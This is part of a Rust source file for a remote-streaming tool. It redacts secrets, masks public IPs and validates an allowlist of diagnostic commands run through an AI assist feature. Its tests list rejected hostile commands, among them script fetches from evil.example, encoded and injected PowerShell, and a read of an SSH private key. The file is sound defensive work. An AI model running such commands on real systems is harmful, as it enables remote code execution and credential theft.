        "x-meshauth",
        "authorization",
        "current_password",
        "currentpassword",
        "temp_password",
        "temppassword",
        "access_token",
        "refresh_token",
        "session_token",
        "auth_token",
        "id_token",
        "transport_key",
        "transportkey",
        "private_key",
        "privatekey",
        "server_cert",
        "servercert",
        "client_cert",
        "clientcert",
        "certificate",
        "client_secret",
        "pairing_pin",
        "set-cookie",
        "invite_code",
        "lease_id",
        "leaseid",
        "password",
        "passwd",
        "passcode",
        "api_key",
        "apikey",
        "secret",
        "ticket",
        "permit",
        "token",
        "cookie",
        "credential",
        "invite",
        "signature",
        "proof",
        "hmac",
        "cert",
        "jwt",
        "pwd",
        "pin",
    ];
    let mut result_lines = Vec::new();
    for line in input.lines() {
        let mut s = redact_invite_urls(line);
        for prefix in ["sk-", "ghp_", "gho_", "AKIA", "Bearer ", "Basic "] {
            s = redact_prefixed_token(&s, prefix);
        }
        // Redact JSON-style `"key": "value"` / `"key":"value"` pairs for all sensitive keys.
        for key in SENSITIVE_KEYS {
            s = redact_json_key(&s, key);
        }
        // Redact `key=value` and `key: value` with identifier-boundary protection.
        for key in SENSITIVE_KEYS {
            let mut search_from = 0;
            while search_from < s.len() {
                if !s.is_char_boundary(search_from) {
                    break;
                }
                let lower = s[search_from..].to_ascii_lowercase();
                let Some(rel_pos) = lower.find(key) else {
                    break;
                };
                let pos = search_from + rel_pos;
                // Enforce identifier boundary before `key` so e.g. `ping:` does not match `pin:`.
                if pos > 0 {
                    let prev = s.as_bytes()[pos - 1];
                    if prev.is_ascii_alphanumeric() || prev == b'_' || prev == b'-' {
                        search_from = pos + key.len();
                        continue;
                    }
                }
                let sep_pos = pos + key.len();
                if sep_pos >= s.len() || !s.is_char_boundary(sep_pos) {
                    break;
                }
                let sep = s.as_bytes()[sep_pos];
                if sep != b'=' && sep != b':' {
                    search_from = sep_pos;
                    continue;
                }
                let val_start = sep_pos + 1;
                let mut val_end = val_start;
                let rest_bytes = s.as_bytes();
                while val_end < rest_bytes.len() && rest_bytes[val_end].is_ascii_whitespace() {
                    val_end += 1;
                }
                // For `Authorization: Bearer ...` / `Authorization: Basic ...` / `Authorization: <scheme> <cred>`
                // keep redacting past a single space when the value starts with an auth scheme.
                let tok_start = val_end;
                let is_quoted = tok_start < rest_bytes.len() && matches!(rest_bytes[tok_start], b'"' | b'\'');
                if is_quoted {
                    let quote = rest_bytes[tok_start];
                    val_end += 1;
                    while val_end < rest_bytes.len() && rest_bytes[val_end] != quote {
                        val_end += 1;
                    }
                    if val_end < rest_bytes.len() && rest_bytes[val_end] == quote {
                        val_end += 1;
                    }
                } else {
                    while val_end < rest_bytes.len()
                        && !rest_bytes[val_end].is_ascii_whitespace()
                        && rest_bytes[val_end] != b','
                        && rest_bytes[val_end] != b';'
                        && rest_bytes[val_end] != b'"'
                    {
                        val_end += 1;
                    }
                    if *key == "authorization" && val_end < rest_bytes.len() && rest_bytes[val_end] == b' ' {
                        let scheme = s[tok_start..val_end].to_ascii_lowercase();
                        if matches!(scheme.as_str(), "bearer" | "basic" | "token" | "digest") {
                            val_end += 1;
                            while val_end < rest_bytes.len()
                                && !rest_bytes[val_end].is_ascii_whitespace()
                                && rest_bytes[val_end] != b','
                                && rest_bytes[val_end] != b';'
                                && rest_bytes[val_end] != b'"'
                            {
                                val_end += 1;
                            }
                        }
                    }
                }
                if val_end > tok_start
                    && s.is_char_boundary(tok_start)
                    && s.is_char_boundary(val_end)
                {
                    s.replace_range(tok_start..val_end, "<REDACTED>");
                    search_from = tok_start + "<REDACTED>".len();
                } else {
                    search_from = val_start;
                }
            }
        }
        result_lines.push(s);
    }
    result_lines.join("\n")
}

fn redact_invite_urls(input: &str) -> String {
    let mut s = input.to_string();
    let mut search_from = 0;
    while search_from < s.len() {
        if !s.is_char_boundary(search_from) {
            break;
        }
        let lower = s[search_from..].to_ascii_lowercase();
        let next_match = [
            ("/join#", 6usize),
            ("/invite#", 8usize),
            ("/pair#", 6usize),
            ("/web#", 5usize),
            ("piulink://", 10usize),
        ]
        .into_iter()
        .filter_map(|(pat, pat_len)| {
            lower.find(pat).and_then(|rel| {
                let start = search_from + rel;
                if pat == "piulink://" {
                    // Find '#' within the same URL token (before whitespace or delimiters)
                    let tail = &s[start + pat_len..];
                    let url_end = tail
                        .find(|c: char| {
                            c.is_ascii_whitespace()
                                || matches!(c, '"' | '\'' | ',' | ';' | ')' | ']' | '}' | '>')
                        })
                        .unwrap_or(tail.len());
                    tail[..url_end]
                        .find('#')
                        .map(|hash_rel| start + pat_len + hash_rel + 1)
                } else {
                    Some(start + pat_len)
                }
            })
        })
        .min();

        let Some(frag_start) = next_match else {
            break;
        };
        let tail = &s[frag_start..];
        if tail.starts_with("<redacted>") {
            search_from = frag_start + "<redacted>".len();
            continue;
        }
        let frag_len = tail
            .find(|c: char| {
                c.is_ascii_whitespace()
                    || matches!(c, '"' | '\'' | ',' | ';' | ')' | ']' | '}' | '>')
            })
            .unwrap_or(tail.len());
        if frag_len == 0 {
            search_from = frag_start;
            continue;
        }
        let frag_end = frag_start + frag_len;
        if s.is_char_boundary(frag_start) && s.is_char_boundary(frag_end) {
            s.replace_range(frag_start..frag_end, "<redacted>");
            search_from = frag_start + "<redacted>".len();
        } else {
            break;
        }
    }
    s
}

fn redact_json_key(input: &str, key: &str) -> String {
    let mut s = input.to_string();
    let needle = format!("\"{key}\"");
    let mut search_from = 0;
    while search_from < s.len() {
        if !s.is_char_boundary(search_from) {
            break;
        }
        let lower = s[search_from..].to_ascii_lowercase();
        let Some(rel_pos) = lower.find(&needle) else {
            break;
        };
        let pos = search_from + rel_pos;
        let mut cursor = pos + needle.len();
        let bytes = s.as_bytes();
        while cursor < bytes.len() && bytes[cursor].is_ascii_whitespace() {
            cursor += 1;
        }
        if cursor >= bytes.len() || bytes[cursor] != b':' {
            search_from = pos + needle.len();
            continue;
        }
        cursor += 1;
        while cursor < bytes.len() && bytes[cursor].is_ascii_whitespace() {
            cursor += 1;
        }
        if cursor < bytes.len() && bytes[cursor] == b'"' {
            let val_start = cursor + 1;
            let mut val_end = val_start;
            while val_end < bytes.len() && bytes[val_end] != b'"' {
                if bytes[val_end] == b'\\' && val_end + 1 < bytes.len() {
                    val_end += 2;
                } else {
                    val_end += 1;
                }
            }
            if val_end > val_start && s.is_char_boundary(val_start) && s.is_char_boundary(val_end) {
                s.replace_range(val_start..val_end, "<REDACTED>");
                search_from = val_start + "<REDACTED>".len();
            } else {
                search_from = val_start;
            }
        } else {
            search_from = cursor;
        }
    }
    s
}

fn redact_prefixed_token(input: &str, prefix: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(idx) = rest.find(prefix) {
        out.push_str(&rest[..idx]);
        let after = &rest[idx + prefix.len()..];
        let tok_len = after
            .bytes()
            .take_while(|b| b.is_ascii_alphanumeric() || *b == b'-' || *b == b'_' || *b == b'.' || *b == b'=' || *b == b'+')
            .count();
        if tok_len >= 8 {
            if prefix == "Bearer " || prefix == "Basic " {
                out.push_str(prefix);
                out.push_str("<REDACTED>");
            } else {
                out.push_str("<REDACTED>");
            }
            rest = &after[tok_len..];
        } else {
            out.push_str(prefix);
            rest = after;
        }
    }
    out.push_str(rest);
    out
}

fn redact_public_ipv4(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i].is_ascii_digit() {
            let start = i;
            while i < bytes.len() && (bytes[i].is_ascii_digit() || bytes[i] == b'.') {
                i += 1;
            }
            let token = &input[start..i];
            if let Some(masked) = maybe_mask_public_ip(token) {
                out.push_str(&masked);
            } else {
                out.push_str(token);
            }
        } else {
            let ch = input[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
    }
    out
}

fn maybe_mask_public_ip(token: &str) -> Option<String> {
    let parts: Vec<&str> = token.split('.').collect();
    if parts.len() != 4 {
        return None;
    }
    let octets: Vec<u8> = parts.iter().filter_map(|p| p.parse::<u8>().ok()).collect();
    if octets.len() != 4 {
        return None;
    }
    let [a, b, _, _] = [octets[0], octets[1], octets[2], octets[3]];
    let is_private_or_local = a == 10
        || a == 127
        || a == 0
        || (a == 192 && b == 168)
        || (a == 172 && (16..=31).contains(&b))
        || (a == 169 && b == 254)
        || (a == 100 && (64..=127).contains(&b));
    if is_private_or_local {
        None
    } else {
        Some(format!("{a}.{b}.x.x"))
    }
}

fn is_private_or_local_ipv6(addr: &std::net::Ipv6Addr) -> bool {
    if addr.is_loopback() || addr.is_unspecified() {
        return true;
    }
    let seg0 = addr.segments()[0];
    // fe80::/10 link-local or fc00::/7 unique-local (ULA)
    (seg0 & 0xffc0) == 0xfe80 || (seg0 & 0xfe00) == 0xfc00
}

fn format_masked_ipv6(addr: &std::net::Ipv6Addr) -> String {
    let s = addr.segments();
    format!("{:x}:{:x}:x:x", s[0], s[1])
}

fn redact_public_ipv6(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        // Bracketed `[2408:...]` (with optional `%zone` inside brackets)
        if bytes[i] == b'[' {
            if let Some(rel_close) = input[i + 1..].find(']') {
                let close = i + 1 + rel_close;
                let inner = &input[i + 1..close];
                let addr_part = inner.split('%').next().unwrap_or(inner);
                if let Ok(v6) = addr_part.parse::<std::net::Ipv6Addr>() {
                    if !is_private_or_local_ipv6(&v6) {
                        out.push('[');
                        out.push_str(&format_masked_ipv6(&v6));
                        out.push(']');
                        i = close + 1;
                        continue;
                    }
                }
            }
        }
        // Unbracketed IPv6 literal
        let prev_is_hex_or_colon =
            i > 0 && (bytes[i - 1].is_ascii_hexdigit() || (bytes[i - 1] == b':' && bytes[i] != b':'));
        if !prev_is_hex_or_colon && (bytes[i].is_ascii_hexdigit() || bytes[i] == b':') {
            let mut end = i;
            let mut colons = 0usize;
            while end < bytes.len() && (bytes[end].is_ascii_hexdigit() || bytes[end] == b':') {
                if bytes[end] == b':' {
                    colons += 1;
                }
                end += 1;
            }
            if colons >= 2 && end - i >= 3 {
                let raw_tok = &input[i..end];
                let candidate = if raw_tok.ends_with("::") || !raw_tok.ends_with(':') {
                    raw_tok
                } else {
                    &raw_tok[..raw_tok.len() - 1]
                };
                if let Ok(v6) = candidate.parse::<std::net::Ipv6Addr>() {
                    if !is_private_or_local_ipv6(&v6) {
                        out.push_str(&format_masked_ipv6(&v6));
                        i += candidate.len();
                        continue;
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn truncate_keeping_priority_lines(input: &str, max_bytes: usize) -> String {
    if input.len() <= max_bytes {
        return input.to_string();
    }
    let lines: Vec<&str> = input.lines().collect();
    let mut priority: Vec<&str> = Vec::new();
    for line in &lines {
        let lower = line.to_ascii_lowercase();
        if lower.contains("error")
            || lower.contains("warn")
            || lower.contains("fail")
            || line.contains("失败")
            || line.contains("异常")
            || lower.contains("exception")
            || lower.contains("denied")
        {
            priority.push(line);
        }
    }

    let mut out = String::new();
    if !priority.is_empty() {
        out.push_str("[关键错误/告警行]\n");
        let budget = max_bytes / 2;
        for line in priority {
            if out.len() + line.len() + 1 > budget {
                break;
            }
            out.push_str(line);
            out.push('\n');
        }
        out.push_str("[输出末尾]\n");
    }

    let remaining = max_bytes.saturating_sub(out.len() + 24);
    let mut tail_start = input.len().saturating_sub(remaining);
    while tail_start < input.len() && !input.is_char_boundary(tail_start) {
        tail_start += 1;
    }
    if tail_start > 0 {
        out.push_str("...[已截断]...\n");
    }
    out.push_str(&input[tail_start..]);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn allows_only_read_only_diagnostic_allowlist() {
        assert!(validate_single_line_command("piulink-host.exe status").is_ok());
        assert!(validate_single_line_command("piulink status").is_ok());
        assert!(validate_single_line_command("netstat -ano").is_ok());
        assert!(validate_single_line_command("ipconfig /all").is_ok());
        assert!(validate_single_line_command("sc query PiuLinkRustStream").is_ok());
        assert!(validate_single_line_command("Get-Service PiuLinkRustStream -ErrorAction SilentlyContinue").is_ok());
        assert!(validate_single_line_command("ping -n 2 127.0.0.1").is_ok());
        assert!(validate_single_line_command("").is_err());
        assert!(validate_single_line_command("echo 1\necho 2").is_err());
        assert!(validate_single_line_command("echo 1\r").is_err());
        assert!(validate_single_line_command("whoami\x03").is_err());
        assert!(validate_single_line_command("echo \x1b[31mred").is_err());
        assert!(validate_single_line_command(&"a".repeat(513)).is_err());
    }

    #[test]
    fn rejects_shell_injection_powershell_primitives_and_arbitrary_binaries() {
        assert!(validate_single_line_command("Get-Service; calc").is_err());
        assert!(validate_single_line_command("echo $(whoami)").is_err());
        assert!(validate_single_line_command("echo `whoami`").is_err());
        assert!(validate_single_line_command("powershell -enc ZQBjAGgAbwA=").is_err());
        assert!(validate_single_line_command("powershell -Command whoami").is_err());
        assert!(validate_single_line_command("iwr https://evil.example/a.ps1").is_err());
        assert!(validate_single_line_command("irm https://evil.example/a.ps1").is_err());
        assert!(validate_single_line_command("Start-Process calc").is_err());
        assert!(validate_single_line_command("Add-Type -TypeDefinition 'class X{}'").is_err());
        assert!(validate_single_line_command("Set-Content foo.txt bar").is_err());
        assert!(validate_single_line_command("& { whoami }").is_err());
        assert!(validate_single_line_command("Get-Service | Out-File x.txt").is_err());
        assert!(validate_single_line_command("cmd /c echo ok & calc").is_err());
        assert!(validate_single_line_command("echo secret > out.txt").is_err());
        assert!(validate_single_line_command("iex 'whoami'").is_err());
        assert!(validate_single_line_command("Invoke-Expression 'whoami'").is_err());
        assert!(validate_single_line_command("Get-Content C:\\Users\\foo\\id_ed25519").is_err());
        assert!(validate_single_line_command("sc delete PiuLinkRustStream").is_err());
    }

    #[test]
    fn sanitizes_paths_tokens_headers_and_public_ips() {
        let raw = r#"User path C:\Users\Alice\AppData\Local\PiuLink
Bearer eyJhbGciOiJIUzI1NiJ9.abcdef
Authorization: Basic dXNlcjpzZWNyZXQ=
X-PiuLink-Token: piu_tok_987654321
private_key=-----BEGIN_PRIVATE_KEY-----
passcode: 849201
pin=654321
ping: ok
token=supersecrettoken123
{"authorization":"Bearer xyz123456","x-piulink-token":"tok999","private_key":"pemdata","passcode":"p1","pin":"1234"}
sk-1234567890abcdef1234
LAN 192.168.1.30 and loopback 127.0.0.1 and WAN 47.93.41.226"#;
        let clean = sanitize_and_truncate_output(raw, 4096);
        assert!(clean.contains(r"C:\Users\<USER>\AppData"));
        assert!(!clean.contains("Alice"));
        assert!(!clean.contains("eyJhbGciOiJIUzI1NiJ9"));
        assert!(!clean.contains("dXNlcjpzZWNyZXQ"));
        assert!(!clean.contains("piu_tok_987654321"));
        assert!(!clean.contains("BEGIN_PRIVATE_KEY"));
        assert!(!clean.contains("849201"));
        assert!(!clean.contains("654321"));
        assert!(clean.contains("ping: ok"));
        assert!(!clean.contains("xyz123456"));
        assert!(!clean.contains("tok999"));
        assert!(!clean.contains("pemdata"));
        assert!(!clean.contains("supersecrettoken123"));
        assert!(!clean.contains("sk-1234567890"));
        assert!(clean.contains("192.168.1.30"));
        assert!(clean.contains("127.0.0.1"));
        assert!(clean.contains("47.93.x.x"));
        assert!(!clean.contains("47.93.41.226"));
    }

    #[test]
    fn truncates_preserving_error_lines() {
        let mut big = String::new();
        big.push_str("ERROR: port 48989 bind failed\n");
        for i in 0..300 {
            big.push_str(&format!("info line number {i} padding padding padding\n"));
        }
        let res = sanitize_and_truncate_output(&big, 512);
        assert!(res.len() <= 560);
        assert!(res.contains("ERROR: port 48989 bind failed"));
    }

    #[test]
    fn redact_secrets_redacts_invite_link_fragments_and_masks_public_ip() {
        let token = "A".repeat(243);
        let raw = format!(
            "invite https://47.93.41.226:8443/piulink/join#{token} and piulink://pair#SUPERSECRET999"
        );
        let clean = sanitize_and_truncate_output(&raw, 4096);
        assert!(!clean.contains(&token));
        assert!(!clean.contains("SUPERSECRET999"));
        assert!(!clean.contains("47.93.41.226"));
        assert!(clean.contains("https://47.93.x.x:8443/piulink/join#<redacted>"));
        assert!(clean.contains("piulink://pair#<redacted>"));
        // Idempotent when already redacted
        assert_eq!(sanitize_and_truncate_output(&clean, 4096), clean);
    }

    #[test]
    fn redact_secrets_handles_multibyte_utf8_and_multiple_keys_without_panicking() {
        let raw = "认证失败 password=very_long_secret_value_12345 中文日志 token=abc123; 密钥 secret=中文秘密 值";
        let clean = sanitize_and_truncate_output(raw, 4096);
        assert!(clean.contains("认证失败"));
        assert!(clean.contains("中文日志"));
        assert!(!clean.contains("very_long_secret_value_12345"));
        assert!(!clean.contains("abc123"));
        assert!(!clean.contains("中文秘密"));
        assert!(clean.contains("password=<REDACTED>"));
        assert!(clean.contains("token=<REDACTED>"));
        assert!(clean.contains("secret=<REDACTED>"));
        assert!(clean.contains("值"));
    }

    #[test]
    fn sanitizes_public_ipv6_spaced_user_paths_protocol_keys_and_pem_blocks() {
        let raw = concat!(
            "P2P {\"type\":\"ready\",\"peer\":\"[2408:8207:1a2b:3c4d::99]:54321\"} ",
            "bare 2001:4860:4860::8888 local ::1 link [fe80::1]:48989 ",
            "票据ticket=tkt_999 leaseId=lease-888 currentPassword=pw_777 serverCert=MIIDCert ",
            r"path C:\Users\John Doe\AppData\Local\PiuLink\host.log ",
            "-----BEGIN PRIVATE KEY-----\nMIIEvgIBADANBgkqhkiG9w0BAQEFAASCBKgwggSkAgEAAoIBAQ\n-----END PRIVATE KEY-----"
        );
        let clean = sanitize_and_truncate_output(raw, 4096);
        assert!(clean.contains("[2408:8207:x:x]:54321"), "got: {clean}");
        assert!(clean.contains("2001:4860:x:x"), "got: {clean}");
        assert!(clean.contains("::1"));
        assert!(clean.contains("[fe80::1]:48989"));
        assert!(!clean.contains("1a2b:3c4d::99"));
        assert!(!clean.contains("4860::8888"));
        assert!(!clean.contains("tkt_999"));
        assert!(!clean.contains("lease-888"));
        assert!(!clean.contains("pw_777"));
        assert!(!clean.contains("MIIDCert"));
        assert!(clean.contains(r"C:\Users\<USER>\AppData\Local\PiuLink\host.log"));
        assert!(!clean.contains("John Doe"));
        assert!(!clean.contains("MIIEvgIBADANBgkqhkiG9w0BAQEFAASCBKgwggSkAgEAAoIBAQ"));
    }

    #[test]
    fn large_output_over_32kb_completes_without_pipe_deadlock() {
        let started = Instant::now();
        let spec = AllowlistedCommand {
            program: PathBuf::from("powershell.exe"),
            args: vec![
                "-NoProfile".into(),
                "-NonInteractive".into(),
                "-Command".into(),
                "Write-Output ('A' * 49152)".into(),
            ],
        };
        let res = execute_allowlisted_spec(&spec, Duration::from_secs(10))
            .expect("large output command should succeed");
        assert!(!res.timed_out, "command should not time out on >32KB output");
        assert_eq!(res.exit_code, 0);
        assert!(
            started.elapsed() < Duration::from_secs(8),
            "command took too long: {:?}",
            started.elapsed()
        );
        assert!(res.sanitized_output.contains("AAAA"));
        assert!(res.sanitized_output.len() <= MAX_OUTPUT_BYTES + 64);
    }

    #[test]
    fn slow_command_hits_timeout_cleanly() {
        let started = Instant::now();
        let res = execute_confirmed_command_with_timeout(
            "ping -n 4 192.0.2.1",
            Duration::from_secs(1),
        )
        .expect("timeout should return Ok(CommandExecutionResult)");
        assert!(res.timed_out, "slow command must report timed_out=true");
        assert_eq!(res.exit_code, -1);
        assert!(res.sanitized_output.contains("执行超时"));
        assert!(
            started.elapsed() < Duration::from_secs(8),
            "timeout cleanup took too long: {:?}",
            started.elapsed()
        );
    }

    #[test]
    fn allows_doctor_strict_routes_and_prefs_while_blocking_invite_secrets_and_mcp() {
        assert_eq!(
            validate_single_line_command("piulink doctor --strict-exit --json"),
            Ok(CommandRisk::ReadOnly)
        );
        assert_eq!(
            validate_single_line_command("piulink routes --probe-all --json"),
            Ok(CommandRisk::ReadOnly)
        );
        assert_eq!(
            validate_single_line_command("piulink routes DeskPC --probe-all --json"),
            Ok(CommandRisk::ReadOnly)
        );
        assert_eq!(
            validate_single_line_command("piulink prefs show --json"),
            Ok(CommandRisk::ReadOnly)
        );
        assert_eq!(
            validate_single_line_command("piulink prefs show \"客厅电脑\" --json"),
            Ok(CommandRisk::ReadOnly)
        );
        assert_eq!(
            validate_single_line_command(
                "piulink prefs set DeskPC --codec hevc --hdr off --auto-bitrate stable --fps 60 --json"
            ),
            Ok(CommandRisk::Config)
        );
        assert_eq!(
            validate_single_line_command("piulink prefs reset DeskPC --json"),
            Ok(CommandRisk::Config)
        );

        // Must never allow invite secret links, password flags, or persistent mcp server mode in AI assist.
        assert!(validate_single_line_command(
            "piulink parse-invite https://example.org/piulink/join#secret --json"
        )
        .is_err());
        assert!(validate_single_line_command(
            "piulink routes https://example.org/piulink/join#secret --json"
        )
        .is_err());
        assert!(validate_single_line_command(
            "piulink prefs set DeskPC --password secret --json"
        )
        .is_err());
        assert!(validate_single_line_command("piulink mcp").is_err());
    }
}
